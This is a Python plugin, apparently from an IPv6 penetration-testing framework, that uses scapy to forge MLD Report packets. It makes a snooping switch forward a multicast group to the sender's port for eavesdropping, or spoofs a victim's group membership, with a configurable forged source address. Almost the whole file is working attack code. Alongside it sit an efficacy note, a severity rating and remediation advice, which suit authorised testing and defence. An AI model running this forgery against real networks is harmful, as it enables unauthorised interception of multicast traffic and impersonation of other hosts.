"""Forged MLD Report - snooping-table injection / eavesdrop (survey 2.5).

Root cause: an MLD Report (type 131 for MLDv1, type 143 for MLDv2) claims membership in a
multicast group. A switch doing MLD snooping uses it to decide which ports a group is
flooded to. Forging a Report makes the switch forward a group to the attacker's port,
turning a stream it should not see into one it receives (eavesdrop), or lets it spoof a
victim's membership. MLDv2 "CHANGE_TO_EXCLUDE {}" is the all-sources join. Reports carry a
Hop-by-Hop Router Alert.
"""
from __future__ import annotations

from scapy.layers.inet6 import (
    ICMPv6MLDMultAddrRec,
    ICMPv6MLReport,
    ICMPv6MLReport2,
    IPv6,
    RouterAlert,
)

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

MLDV2_ALL_ROUTERS = "ff02::16"   # all MLDv2-capable routers
_CHANGE_TO_EXCLUDE = 4           # join all sources (RFC 3810 Sec 5.2.12)


class ReportInject(AttackPlugin):
    id = "mld-report-inject"
    name = "Forged MLD Report (snooping injection / eavesdrop)"
    category = "mld"
    aliases = ("mld-report", "mld-join")
    description = (
        "Forge an MLD Report to make a snooping switch forward a multicast group to this "
        "port (eavesdrop) or to spoof a victim's group membership."
    )
    survey_ref = "2.5"
    rfc_refs = ("RFC 2710", "RFC 3810", "RFC 2711")
    efficacy = (
        "Injects snooping state only on a switch that trusts unauthenticated Reports on access "
        "ports; MLD-snooping report validation or router-port locking defeats it."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("version", "MLD version", default="2", choices=["1", "2"]),
            PluginOption("group", "multicast group to join", default="ff38::1234"),
            PluginOption("spoof-src", "source to forge", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.opt("spoof-src") or ctx.src_ip
        group = ctx.opt("group", "ff38::1234")

        if str(ctx.opt("version", "2")) == "2":
            rec = ICMPv6MLDMultAddrRec(dst=group, rtype=_CHANGE_TO_EXCLUDE)
            report = ICMPv6MLReport2(records=[rec])
            dst = MLDV2_ALL_ROUTERS
        else:
            report = ICMPv6MLReport(mladdr=group)
            dst = group  # MLDv1 reports are sent to the group itself

        eth = wire.ether_for(dst, src_mac)
        ip = IPv6(src=src_ip, dst=dst, hlim=1)
        return [eth / ip / wire.hop_by_hop([RouterAlert(value=0)]) / report]

    def remediation(self) -> str:
        return (
            "Restrict MLD snooping to learn membership only from trusted ports; rate-limit "
            "reports; bind multicast forwarding to authenticated subscribers where possible."
        )
